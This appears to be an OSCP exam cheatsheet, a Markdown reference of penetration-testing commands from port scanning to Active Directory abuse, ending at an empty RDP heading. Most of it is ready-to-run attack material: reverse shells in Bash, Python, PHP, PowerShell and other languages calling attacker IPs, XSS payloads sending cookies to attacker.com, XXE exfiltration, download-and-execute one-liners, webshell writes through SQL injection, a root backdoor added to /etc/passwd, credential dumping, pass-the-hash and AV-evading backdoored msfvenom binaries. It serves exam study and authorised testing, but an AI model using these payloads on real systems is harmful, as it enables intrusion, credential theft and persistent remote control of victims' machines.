# OSCP Exam Cheatsheet

---

## Table of Contents

1. [Network Basics](#network-basics)
2. [Port Scanning](#port-scanning)
3. [Common Ports & Services](#common-ports--services)
4. [Web Methodology](#web-methodology)
5. [Web Vulnerabilities](#web-vulnerabilities)
6. [Reverse Shells](#reverse-shells)
7. [Windows Privilege Escalation](#windows-privilege-escalation)
8. [Linux Privilege Escalation](#linux-privilege-escalation)
9. [Password Attacks](#password-attacks)
10. [Post Exploitation & File Transfer](#post-exploitation--file-transfer)
11. [Pivoting & Tunneling](#pivoting--tunneling)
12. [Active Directory](#active-directory)
13. [MSFvenom Payloads](#msfvenom-payloads)
14. [Misc & Tips](#misc--tips)

---

## Network Basics

### Wireshark

```bash
# Capture filter: applied while capturing
# Display filter: applied to already captured traffic
# Follow TCP stream: right-click > Follow TCP Stream
```

### TCPDump

```bash
tcpdump -r password.pcap
tcpdump -n -r password.pcap | awk -F " " '{print $3}' | sort -u | head
tcpdump -n src host 172.16.40.10 -r password.pcap
tcpdump -n dst host 172.16.40.10 -r password.pcap
tcpdump -n port 81 -r password.pcap
tcpdump -nX -r password.pcap
# PSH+ACK flags (byte 13 = 24 decimal)
tcpdump -A -n 'tcp[13]=24' -r password.pcap
# Listen on interface
tcpdump -i eth0
```

### Host Discovery

```bash
arp-scan $ip/24
netdiscover
netdiscover -r $ip/24
nmap -sn -v -PE 192.168.*.1        # ping gateway sweep
netdiscover -i eth0 -r 10.10.10.0/24 -c 20
nc -nvv -w 1 -z $ip 3388-3390      # netcat port scan
```

---

## Port Scanning

### Nmap

```bash
# Quick scan
nmap -O -sV -Pn -oA nmap/quick -v -T4 10.10.10.10

# Full port scan
nmap -Pn -p- -oA nmap/full -v -T4 10.10.10.10

# Script + version on specific port
nmap -Pn -p 139 -sC -sV -v -T4 -oA nmap/port 10.10.10.10

# Vuln scripts
nmap -Pn -p- -sV --script "vuln and safe" -vvv -T4 -oA nmap/vuln 10.10.10.10

# Through proxy (no SYN)
nmap -O -sT -Pn -oA nmap/proxy -v -T4 10.10.10.10

# VPN (needs full connect)
nmap -sT -p- --min-rate=1000 -vvvvv 10.10.10.10 -T4 -oA nmap/full

# Specific examples
nmap -v -p 80 --script=http-vuln-cve2010-2861 192.168.1.210
nmap -v -p 21 --script=ftp-anon.nse 192.168.1.200-254
nmap -v -p 139,445 --script=smb-security-mode 192.168.1.100
nmap -v -p 80 --script=http-vuln-cve2011-3192 192.168.11.205-210
```

### Unicornscan

```bash
unicornscan -i tap0 -I -mT $IP:a
unicornscan -i tap0 -Iv -mU $IP
uniscan -u 10.10.10.10 -qweds
```

---

## Common Ports & Services

### FTP (21)

```bash
ftp -p 10.10.10.15
# Check: anon login, upload (put), version exploits
# FTP bounce scan
nmap -T0 -v -b username:password@ftpserver.tld:21 victim.tld
```

### SSH (22)

```bash
hydra -s 22 -l user -P passwords.txt <ip> ssh
hydra -s 22 -L users.txt -P passwords.txt <ip> ssh
```

### Telnet (23)

```bash
telnet <ip> <port>
# MSF: use auxiliary/scanner/telnet/telnet_login
```

### DNS (53)

```bash
whois <domain>
dig axfr @dns-server domain.name
dig -x 10.10.10.13 @10.10.10.13
nslookup <domain>
host -t ns domain.com
host -l domain.com <dns-server>
dnsrecon -d megacorpone.com -t axfr
dnsenum zonetransfer.me
theharvester -d cisco.com -l 500 -b all
# Reverse lookup brute force
for ip in $(seq 155 190); do host 50.7.67.$ip; done | grep -v "not found"
```

### SMB / NetBIOS (138/139/445)

```bash
nmap -v -p 139,445 --script smb-vuln-* 192.168.56.101
nbtscan -r 192.168.11.0/24
enum4linux -a 192.168.56.101
smbmap -H 10.10.10.161
smbmap -H 10.10.10.16 -R DATA
smbmap -H 10.10.10.16 -R DATA --download 'Data\\Search\\archivo.txt'
smbmap -u user -p pass -H 10.10.10.16 -R DATA
smbclient \\\\$ip\\$share -I target -N
smbclient -N -L 192.168.168.168
rpcclient -U "" target
nmblookup -A target
# Mount share
mount -t cifs -o user=USERNAME,sec=ntlm,dir_mode=0077 "//10.10.10.10/Share" /mnt/cifs
# Shell with creds
psexec.py domain/administrator:@host
winexe -U Administrator //10.0.0.0 "cmd.exe"
```

### SNMP (UDP 161/169)

```bash
nmap -sU --open -p 161 192.168.45.101-190 -oG mega-snmp.txt
onesixtyone -c community -i ips
snmpwalk -c public -v1 <ip>
snmpwalk -c public -v1 <ip> 1.3.6.1.4.1.77.1.2.25   # users
snmpwalk -c public -v1 <ip> 1.3.6.1.2.1.25.4.2.1.2  # processes
snmpwalk -c public -v1 <ip> 1.3.6.1.2.1.6.13.1.3    # open TCP ports
```

### SMTP (25/587)

```bash
nc -nv <ip> 25
VRFY root
smtp-user-enum -M VRFY -U users.txt -t 10.0.0.1
smtp-user-enum -M EXPN -u admin -t 10.0.0.1
smtp-user-enum -M RCPT -U users.txt -T mail-servers.txt
nmap --script smtp-open-relay -p 25 <ip>
```

### NFS / RPC (111/2049)

```bash
showmount -e <ip>
rpcinfo -p <ip>
rpcdump.py <ip>
nmap -Pn -sV --script=nfs* <ip>
mount -o nolock <ip>:/remote /local/path
# Check /etc/exports for no_root_squash
```

### MS-SQL (1433)

```bash
mssqlclient.py -windows-auth reporting@10.10.10.125
# In SQL shell:
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
SQL> exec xp_dirtree '\\10.10.14.6\share\file'   # steal NTLM hash via Responder
SQL> xp_cmdshell powershell iex(new-object net.webclient).downloadstring("http://10.10.14.6/shell.ps1")
sqsh -S 10.10.10.59 -U sa -P 'password'
```

### MySQL (3306)

```bash
# Write webshell
SELECT "<?php passthru($_GET['cmd']); ?>" into dumpfile '/var/www/html/shell.php';
# Read files
select load_file('/etc/passwd');
# Hex encode and write
select 0x3c3f70687020706870696e666f28293b203f3e into outfile "/var/www/html/phpinfo.php";
```

### LDAP (389)

```bash
ldapsearch -h <ip> -p 389 -x -s base -b '' "(objectClass=*)" "*" +
ldapsearch -x -h <ip> -p 389 -D 'SVC_TGS' -w 'password' -b "dc=domain,dc=htb" \
  -s sub "(&(objectCategory=person)(objectClass=user)(!(useraccountcontrol:1.2.840.113556.1.4.803:=2)))" samaccountname
```

### Redis (6379)

```bash
redis-cli -h <ip>
# Enumerate, write SSH keys, webshells, etc.
```

### VNC (5900)

```bash
vncviewer hostname -passwd ~/.secret/passvnc
```

### Kerberos (88)

```bash
nmap --script krb5-enum-users <ip>
```

### Rsync (873)

```bash
nmap --script rsync-list-modules <ip>
rsync rsync://<ip>/
```

---

## Web Methodology

### Fingerprinting

```bash
nikto -C all -h http://$ip
whatweb http://$ip
wafw00f http://$ip
# Banner grab
nc 192.168.0.10 80
GET / HTTP/1.1
Host: 192.168.0.10
```

### Directory Fuzzing

```bash
dirb http://$ip /usr/share/dirb/wordlists/common.txt
ffuf -u http://10.10.10.10/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,204,301,302,307,401 -o results.txt
gobuster dir -f -r -k --wordlist /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -u http://10.10.10.56:80
gobuster dir -f -r -k --wordlist /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -x .php,.html -u http://10.10.10.56:80/cgi-bin/
wfuzz -c -w /usr/share/wfuzz/wordlist/general/common.txt http://10.10.10.10/FUZZ
```

### Wordlist Locations

| Tool      | Path                                    |
|-----------|-----------------------------------------|
| SecLists  | `/usr/share/seclists/`                  |
| DirB      | `/usr/share/dirb/wordlists/`            |
| Wfuzz     | `/usr/share/wfuzz/wordlist/`            |
| Dirbuster | `/usr/share/wordlists/dirbuster/`       |

### CMS Scanning

```bash
# WordPress
wpscan --url http://sandbox.local --enumerate ap,at,cb,dbe -o out.txt
# Joomla
joomscan -ec -u http://target.htb
# Drupal
droopescan scan drupal -u 10.10.10.102:80
```

---

## Web Vulnerabilities

### Local / Remote File Inclusion

```bash
# LFI
https://target/page.php?file=../../../etc/passwd
https://target/page.php?file=....//....//....//etc/passwd   # non-recursive bypass
https://target/page.php?file=..%252f..%252fetc/passwd        # double URL encode

# RFI (needs allow_url_include=On)
http://target/page.php?file=http://attacker/evil.php%00

# LFI → RCE via PHP wrappers
http://target/page.php?page=expect://whoami
http://target/page.php?page=php://filter/convert.base64-encode/resource=config.php
http://target/page.php?page=data://text/plain;base64,<base64_phpcode>
http://target/fi/?page=php://input&cmd=ls   # POST body: <?php system($_GET['cmd']); ?>

# Log poisoning
# 1. Inject PHP via SSH: ssh '<?php system($_GET["cmd"]); ?>'@<ip>
# 2. Include log: ?page=/var/log/auth.log&cmd=whoami
# Common log paths
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/auth.log
/var/log/vsftpd.log
/var/log/sshd.log
```

### SQL Injection

```bash
# Error-based MSSQL
http://site/page.asp?id=1 or 1=convert(int,(USER))--

# Union-based – find column count
?id=1 order by 1--
?id=1 order by N--   # increment until error
?id=-1 union select 1,2,3,4,5,6--
?id=-1 union select 1,2,3,4,@@version,6--
?id=-1 union select 1,2,3,4,table_name,6 FROM information_schema.tables--
?id=-1 union select 1,2,3,4,column_name,6 FROM information_schema.columns WHERE table_name='users'--

# Blind – time-based MSSQL
'; IF (1=1) WAITFOR DELAY '0:0:5'--
id=738-sleep(5)   # MySQL

# Write webshell via UNION
?id=-1 UNION SELECT 1,2,3,4,"<?php system($_GET['cmd']); ?>",6 INTO OUTFILE '/var/www/html/shell.php'--

# MSSQL xp_cmdshell
'; exec master.dbo.xp_cmdshell 'whoami'--
EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--

# Capture NTLM via xp_dirtree
'+EXEC+master.sys.xp_dirtree+'\\10.10.14.9\share--

# SQLMap
sqlmap -u "http://target/page.php?id=1" --dbms=mysql --dump --threads=5
sqlmap -u "http://target" --crawl=1
```

### XSS

```bash
# Basic payloads
<script>alert(document.domain)</script>
<img src=1 onerror=alert(1)>
"><script>alert(document.domain)</script>
" autofocus onfocus=alert(document.domain) x="
<a href="javascript:alert(document.domain)">click</a>

# Steal cookies
<script>new Image().src="http://attacker/steal?c="+document.cookie;</script>
<script>fetch('https://attacker.com',{method:'POST',mode:'no-cors',body:document.cookie});</script>
```

### SSRF

```bash
# Internal access
stockApi=http://localhost/admin
stockApi=http://192.168.0.68/admin

# Bypasses
http://127.1/admin
http://2130706433/admin      # decimal IP
https://expected-host@evil-host
https://evil-host#expected-host
http://localhost:80%2523@stock.weliketoshop.net/admin/  # double URL encode
```

### XXE

```xml
<!-- Retrieve file -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>

<!-- SSRF via XXE -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://internal.server/"> ]>

<!-- Blind OOB exfiltration (host malicious.dtd on attacker) -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/malicious.dtd"> %xxe;]>
```

### Upload Bypass

```bash
# Extension variants
.phtml .php3 .php4 .php5 .php7 .inc   # PHP
.aspx .asp                              # ASP

# Magic bytes (PNG header) + PHP
echo '89 50 4E 47 0D 0A 1A 0A' | xxd -p -r > shell.php.png

# MIME type bypass via Content-Type manipulation in Burp
```

### Command Injection

```bash
https://target/page.php?id=1 && nc -e /bin/sh attacker 4444
https://target/page.php?id=1; whoami
```

### WebDAV

```bash
davtest -url http://<target>
cadaver http://<target>
```

---

## Reverse Shells

### Bash

```bash
bash -i >& /dev/tcp/10.10.14.6/4444 0>&1
exec 5<>/dev/tcp/IP/80; cat <&5 | while read line; do $line 2>&5 >&5; done
```

### Netcat

```bash
nc -nlvp 4444
rlwrap nc -nlvp 4444
# Target
nc -nv 10.10.0.25 4444 -e /bin/bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc attacker 4444 >/tmp/f
```

### Python

```bash
python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect(("10.10.14.6",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/sh","-i"])'
```

### PHP

```bash
php -r '$sock=fsockopen("10.10.14.6",4444); exec("/bin/bash -i <&3 >&3 2>&3");'
<?php exec("nohup bash -c 'bash -i >& /dev/tcp/10.10.14.6/4444 0>&1'"); ?>
```

### PowerShell

```powershell
powershell -NoP -W Hidden -Exec Bypass -c "iex(New-Object Net.WebClient).DownloadString('http://10.10.14.6/Invoke-PowerShellTcp.ps1')"
# From cmd shell:
echo IEX(New-Object System.Net.WebClient).downloadString('http://10.10.14.6/shell.ps1') | powershell -noprofile -ep bypass
```

### Socat

```bash
# Attacker
socat file:`tty`,raw,echo=0 tcp-listen:4444
# Target
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.6:4444
# Static binary
wget -q https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/socat -O /tmp/socat
chmod +x /tmp/socat
```

### Other Languages

```bash
# Perl
perl -e 'use Socket;$i="10.10.14.6";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
# Ruby
ruby -rsocket -e 'f=TCPSocket.open("10.10.14.6",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
# Java
r = Runtime.getRuntime(); p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/attacker/4444;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[]); p.waitFor()
```

### Upgrading Shell (TTY)

```bash
# Step 1 (target)
python3 -c 'import pty; pty.spawn("/bin/bash")'
Ctrl+Z

# Step 2 (kali)
stty raw -echo; fg

# Step 3 (target)
reset
export SHELL=bash; export TERM=xterm-256color
stty rows 38 columns 116
```

---

## Windows Privilege Escalation

### Automated Tools

```powershell
# PowerUp
powershell.exe -nop -ep bypass -c "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.14/PowerUp.ps1'); Invoke-AllChecks"

# WinPEAS
powershell.exe -ExecutionPolicy Bypass -NonInteractive -NoProfile "IEX(New-Object System.Net.WebClient).downloadFile('http://10.10.14.6/winPEAS64.exe','C:\Users\user\wp.exe')"
.\wp.exe
```

### Manual Enumeration

```powershell
# System info
systeminfo
wmic qfe
set
Get-ChildItem Env: | ft Key,Value

# Users
whoami /priv
net users
net localgroup Administrators
qwinsta

# Processes & Services
tasklist /svc
Get-WmiObject win32_service | Select Name, State, PathName | Where {$_.State -like 'Running'}
netstat -ano

# Installed software
Get-ChildItem 'C:\Program Files','C:\Program Files (x86)' | ft Parent,Name,LastWriteTime

# Scheduled tasks
schtasks /query /fo LIST 2>nul | findstr TaskName
Get-ScheduledTask | where {$_.TaskPath -notlike "\Microsoft*"} | ft TaskName,TaskPath,State

# Registry autologon
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr "DefaultUserName DefaultDomainName DefaultPassword"

# Passwords in registry
reg query HKCU /f password /t REG_SZ /s
reg query HKLM /f password /t REG_SZ /s

# Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\\" | findstr /i /v '"'

# Weak service permissions
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Authenticated Users" *

# AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### Key Techniques

#### AlwaysInstallElevated

```bash
msfvenom -p windows/exec CMD='net localgroup administrators user /add' -f msi-nouac -o setup.msi
# Target:
msiexec /quiet /qn /i C:\Temp\setup.msi
```

#### Unquoted Service Path

```bash
# If path: C:\Program Files\My Service\service.exe (unquoted)
# Windows tries: C:\Program.exe, C:\Program Files\My.exe, etc.
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o shell.exe
# Copy to writable segment: C:\Program.exe
net stop "ServiceName" && net start "ServiceName"
```

#### Weak Service Binary Permissions

```bash
icacls "C:\Program Files\Serviio\bin\ServiioService.exe"
# If BUILTIN\Users:(F) — replace binary
i686-w64-mingw32-gcc adduser.c -o adduser.exe
move adduser.exe "C:\Program Files\Serviio\bin\ServiioService.exe"
net stop Serviio && net start Serviio
```

#### DLL Hijacking

```bash
# 1. Find process with missing DLL (Procmon: filter NAME NOT FOUND + .dll)
# 2. Confirm write permissions to the search path
icacls C:\path\to\inject
# 3. Create malicious DLL
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f dll -o evil.dll
# 4. Copy to path and restart service
```

#### Token Impersonation (JuicyPotato / RoguePotato)

```powershell
whoami /priv   # Look for SeImpersonatePrivilege or SeAssignPrimaryToken
JuicyPotato.exe -l 1337 -p cmd.exe -t * -c {CLSID}
```

#### GPP / cPassword

```bash
findstr /S /I cpassword \\<FQDN>\sysvol\<FQDN>\policies\*.xml
gpp-decrypt <cpassword_value>
# PowerUp
Get-CachedGPPPassword
Get-GPPPassword
```

#### UAC Bypass (fodhelper)

```bash
# Check manifest for autoElevate
sigcheck.exe -a -m C:\Windows\System32\fodhelper.exe
# Modify HKCU registry key that fodhelper reads
# Point it to cmd.exe → runs as high integrity
```

#### Stored Credentials

```bash
cmdkey /list
# Use saved creds
runas /user:DOMAIN\Administrator /savecred "powershell -c IEX(New-Object Net.WebClient).downloadString('http://attacker/shell.ps1')"

# Common cred files
C:\unattend.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\system32\sysprep.inf
C:\inetpub\wwwroot\web.config
```

### Windows Exploit Suggester

```bash
# On Kali
python windows-exploit-suggester.py -d mssb.xls -i systeminfo.txt -l
# WES-NG
wes.py systeminfo.txt --exploits-only -i "Elevation of Privilege"
# Watson (on box)
Watson.exe
```

---

## Linux Privilege Escalation

### Automated Tools

```bash
./linpeas.sh
curl http://attacker/LinEnum.sh | bash
python linuxprivchecker.py
```

### Manual Enumeration

```bash
# OS & kernel
uname -a; cat /etc/issue; cat /etc/*-release
cat /proc/version

# Users
id; whoami; last; cat /etc/passwd; cat /etc/shadow

# Sudo
sudo -l

# SUID/SGID
find / -perm -u=s -type f 2>/dev/null
find / -perm -g=s -type f 2>/dev/null
find / -user root -perm -4000 -print 2>/dev/null

# Cron jobs
cat /etc/crontab; cat /etc/cron.d/*; crontab -l
ls -alh /var/spool/cron

# Writable files
find / -writable -type f 2>/dev/null
find / -xdev -type d \( -perm -0002 -a ! -perm -1000 \) -print

# Network
netstat -antup; cat /etc/hosts

# Processes (as other users)
ps aux | grep root
# Use pspy for live monitoring

# Capabilities
getcap -r / 2>/dev/null

# NFS exports (check no_root_squash)
cat /etc/exports; showmount -e <ip>
```

### Key Techniques

#### Sudo Abuse

```bash
sudo su
sudo /bin/bash
sudo -u otheruser /bin/tar   # per sudo -l output
# GTFOBins: https://gtfobins.github.io/
```

#### SUID Abuse (GTFOBins examples)

```bash
find . -exec /bin/sh \; -quit         # find with SUID
xxd /etc/shadow | xxd -r              # xxd with SUID
taskset 1 /bin/bash -p                # taskset with SUID
```

#### Cron + Wildcard Injection

```bash
# If cron runs: tar -zcf backup.tgz *
echo "mkfifo /tmp/s; nc attacker 443 0</tmp/s | /bin/sh >/tmp/s 2>&1; rm /tmp/s" > shell.sh
chmod +x shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > --checkpoint=1
```

#### PATH Hijacking

```bash
# If cron/sudo runs binary without full path
export PATH=.:$PATH
echo '#!/bin/bash\nbash -i >& /dev/tcp/attacker/4444 0>&1' > cat
chmod +x cat
```

#### Linux Capabilities

```bash
getcap -r / 2>/dev/null
# Example: python3 with cap_setuid
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
```

#### NFS no_root_squash

```bash
showmount -e <ip>
mount <ip>:/export /mnt/nfs
# Create SUID binary as root on attacker, place in mounted share
cat > /mnt/nfs/shell.c << 'EOF'
#include<unistd.h>
void main(){setuid(0);setgid(0);system("/bin/sh");}
EOF
gcc /mnt/nfs/shell.c -o /mnt/nfs/shell
chmod u+s /mnt/nfs/shell
# Execute on target
/mnt/nfs/shell
```

#### Docker Escape

```bash
docker run -v /:/hostOS -i -t chrisfosterelli/rootplease
```

#### Hash in /etc/passwd

```bash
# Old systems allow hash directly in /etc/passwd
perl -le 'print crypt("password","aa")'
echo 'root2:aaKNIEDOaueR6:0:0:root:/root:/bin/bash' >> /etc/passwd
su root2
```

---

## Password Attacks

### Hash Identification

```bash
hash-identifier
hashid <hash>
```

### Wordlist Generation

```bash
crunch 6 6 0123456789ABCDEF -o list.txt
crunch 4 4 -f /usr/share/crunch/charset.lst mixalpha -o mixed.txt
cewl http://target.com -m 6 -w cewl.txt
john --wordlist=cewl.txt --rules --stdout > mutated.txt
```

### Hashcat

```bash
hashcat -m 1000  -a 0 hash.txt rockyou.txt    # NTLM
hashcat -m 5500  -a 0 hash.txt rockyou.txt    # NTLMv1
hashcat -m 5600  -a 0 hash.txt rockyou.txt    # NTLMv2
hashcat -m 3000  -a 3 hash.txt               # LM
hashcat -m 500   -a 0 hash.txt rockyou.txt    # md5crypt
hashcat -m 1800  -a 0 hash.txt rockyou.txt    # sha512crypt
hashcat -m 13100 -a 0 hash.txt rockyou.txt    # Kerberoast (TGS)
hashcat -m 18200 -a 0 hash.txt rockyou.txt    # AS-REP roast
```

### John the Ripper

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --format=nt hash.txt --wordlist=rockyou.txt
john --format=netntlmv2 hash.txt
# SSH key
python /usr/share/john/ssh2john.py id_rsa > id_rsa.hash
john --wordlist=rockyou.txt id_rsa.hash
# Unshadow
unshadow /etc/passwd /etc/shadow > combined.txt
john combined.txt --wordlist=rockyou.txt
```

### Online / Brute Force

```bash
hydra -l admin -P rockyou.txt <ip> ssh
hydra -L users.txt -P rockyou.txt <ip> ssh -t 4
hydra -L users.txt -P rockyou.txt <ip> http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
medusa -h <ip> -u admin -P rockyou.txt -M http -m DIR:/admin -T 20
ncrack -v -f --user administrator -P rockyou.txt rdp://<ip>,CL=1
crowbar -b rdp -s <ip>/32 -u admin -C rockyou.txt -n 1
```

### Dumping Hashes (Windows)

```bash
# SAM dump (offline)
pwdump SYSTEM SAM
python secretsdump.py -sam SAM -system SYSTEM LOCAL

# Registry (on box)
reg save hklm\sam C:\sam
reg save hklm\system C:\system

# Domain controller (NTDS)
python secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL -outputfile hashes

# Pass the Hash
psexec.py -hashes :nthash domain/administrator@<ip> cmd.exe
pth-winexe -U administrator%aad3b435b51404eeaad3b435b51404ee:<nthash> //<ip> cmd
```

### Responder (LLMNR/NBT-NS Poisoning)

```bash
responder -I tun0 -rv
# Then crack captured NTLMv2 hashes with hashcat -m 5600
```

---

## Post Exploitation & File Transfer

### Python HTTP Server

```bash
python3 -m http.server 80
python2 -m SimpleHTTPServer 80
```

### SMB Server (Impacket)

```bash
# Kali
impacket-smbserver myshare /tmp/share -smb2
# Windows
net use M: \\<kali-ip>\myshare
\\<kali-ip>\myshare\tool.exe
```

### PowerShell Download

```powershell
# Download to file
IEX(New-Object System.Net.WebClient).downloadFile('http://10.10.14.6/tool.exe','C:\Users\user\tool.exe')

# Execute in memory
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.6/PowerUp.ps1')

# wget style
powershell wget "http://10.10.14.6/nc.exe" -outfile "nc.exe"
```

### Certutil

```powershell
certutil.exe -urlcache -split -f "http://10.10.14.6/nc.exe" nc.exe
```

### SCP

```bash
scp file.txt user@remote:/path/to/destination
```

### TFTP

```bash
# Kali
atftpd --daemon --port 69 /tftp
# Windows target
tftp -i 192.168.30.5 GET nc.exe
```

---

## Pivoting & Tunneling

### SSH Tunneling

```bash
# Local forward: access remote host through SSH
ssh -L 8080:172.24.0.2:80 user@pivot
# Remote forward: expose local port through SSH
ssh -R 8081:127.0.0.1:8080 user@kali
# Dynamic SOCKS proxy
ssh -D 1080 user@pivot
```

### Proxychains

```bash
# /etc/proxychains.conf → socks5 127.0.0.1 1080
proxychains nmap -sT -Pn -p 80,443 172.16.1.0/24
proxychains curl http://172.16.1.10/
```

### Chisel

```bash
# Kali
./chisel server -p 8000 --reverse

# Remote tunnel (access port on target's network from Kali)
./chisel client 10.10.14.6:8000 R:127.0.0.1:8001:172.19.0.3:80

# SOCKS proxy via Chisel
# Target:
./chisel client 10.10.14.6:8000 R:8001:127.0.0.1:1080
./chisel server -p 8001 --socks5
# Kali:
./chisel client 127.0.0.1:8001 socks
```

### Socat Port Forward

```bash
./socat TCP4-LISTEN:8083,fork TCP4:62.41.90.2:443
```

### Plink (Windows)

```bash
plink.exe 10.10.14.6 -P 22 -C -N -L 0.0.0.0:4445:10.10.14.6:4443 -l kaliuser -pw pass
plink.exe 10.10.14.6 -P 22 -C -N -D 1080 -l kaliuser -pw pass
```

---

## Active Directory

### Enumeration

```bash
# BloodHound collection
SharpHound.exe -c All
bloodhound-python -u user -p pass -d domain.htb -ns <dc-ip> -c all

# LDAP enumeration
ldapsearch -x -h <dc-ip> -b "DC=domain,DC=htb"
ldapsearch -x -h <dc-ip> -D 'user@domain.htb' -w 'pass' -b "DC=domain,DC=htb" "(objectClass=user)"

# SMB / RPC
enum4linux -a <dc-ip>
rpcclient -U "user%pass" <dc-ip>
  > enumdomusers
  > enumdomgroups
  > queryuser <RID>
```

### Kerberoasting

```bash
GetUserSPNs.py domain.htb/user:pass -dc-ip <dc-ip> -request
hashcat -m 13100 tgs_hashes.txt rockyou.txt
```

### AS-REP Roasting

```bash
GetNPUsers.py domain.htb/ -usersfile users.txt -dc-ip <dc-ip> -no-pass -format hashcat
hashcat -m 18200 asrep_hashes.txt rockyou.txt
```

### Pass the Hash / Pass the Ticket

```bash
psexec.py -hashes :nthash domain/administrator@<ip>
wmiexec.py -hashes :nthash domain/administrator@<ip>
evil-winrm -i <ip> -u administrator -H <nthash>
# Pass the Ticket
getTGT.py domain.htb/user:pass
KRB5CCNAME=user.ccache psexec.py -k -no-pass domain.htb/user@<dc>
```

### DCSync

```bash
secretsdump.py -just-dc domain/user:pass@<dc-ip>
secretsdump.py -just-dc-user administrator domain/user:pass@<dc-ip>
```

### RBCD (Resource-Based Constrained Delegation)

```bash
# Add fake machine account
addcomputer.py -computer-name 'FAKE$' -computer-pass 'FakePass123' -dc-ip <dc-ip> domain.htb/user:pass

# Set msDS-AllowedToActOnBehalfOfOtherIdentity on target
rbcd.py -delegate-from 'FAKE$' -delegate-to 'TARGET$' -action write -dc-ip <dc-ip> domain.htb/user:pass

# Get service ticket
getST.py -spn cifs/target.domain.htb -impersonate Administrator -dc-ip <dc-ip> domain.htb/'FAKE$':'FakePass123'

# Use ticket
KRB5CCNAME=Administrator.ccache psexec.py -k -no-pass domain.htb/Administrator@target.domain.htb
```

### ADCS Abuse

```bash
# Enumerate templates (ESC1)
certipy find -u user@domain.htb -p pass -dc-ip <dc-ip> -vulnerable

# Request cert as domain admin (ESC1)
certipy req -u user@domain.htb -p pass -ca 'CA-Name' -template 'VulnTemplate' -upn administrator@domain.htb -dc-ip <dc-ip>

# Authenticate with cert
certipy auth -pfx administrator.pfx -dc-ip <dc-ip>
```

### Shadow Credentials

```bash
pywhisker.py -d domain.htb -u attacker -p pass --target victim --action add
# Then use PKINITtools to get TGT
```

### SYSVOL / GPP Password

```bash
findstr /S /I cpassword \\domain.htb\sysvol\domain.htb\policies\*.xml
gpp-decrypt <cpassword>
```

---

## MSFvenom Payloads

```bash
# List all payloads
msfvenom -l

# Linux
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f elf > shell.elf

# Windows
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe > shell.exe
msfvenom -p windows/shell/reverse_tcp LHOST=<ip> LPORT=4444 -f exe > shell.exe

# Encoded (AV bypass)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -e x86/shikata_ga_nai -i 9 -f exe > encoded.exe

# Embedded in legit binary
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe -e x86/shikata_ga_nai -i 9 -x plink.exe -o backdoor.exe

# Web shells
msfvenom -p php/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f raw > shell.php
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f asp > shell.asp
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<ip> LPORT=4444 -f raw > shell.jsp
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<ip> LPORT=4444 -f war > shell.war

# MSI (AlwaysInstallElevated)
msfvenom -p windows/exec CMD='net localgroup administrators user /add' -f msi-nouac -o setup.msi

# Add user
msfvenom -p windows/adduser USER=hacker PASS=Hacker123$ -f exe > adduser.exe

# Multi/handler
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <ip>
set LPORT 4444
run
```

---

## Misc & Tips

### Tmux Cheatsheet

```
Ctrl+b c        new window
Ctrl+b d        detach
Ctrl+b z        zoom panel
Ctrl+b Space    change layout
tmux new -s name
tmux a -t name
tmux ls
```

### Useful One-Liners

```bash
# Clean carriage returns from scripts
sed -i -e 's/\r$//' script.sh

# Steganography
steghide extract -sf image.png

# Data stream (Windows)
dir /R
more < file.txt:hidden.txt
powershell Get-Content -Path "file.txt" -Stream "hidden.txt"

# RDP
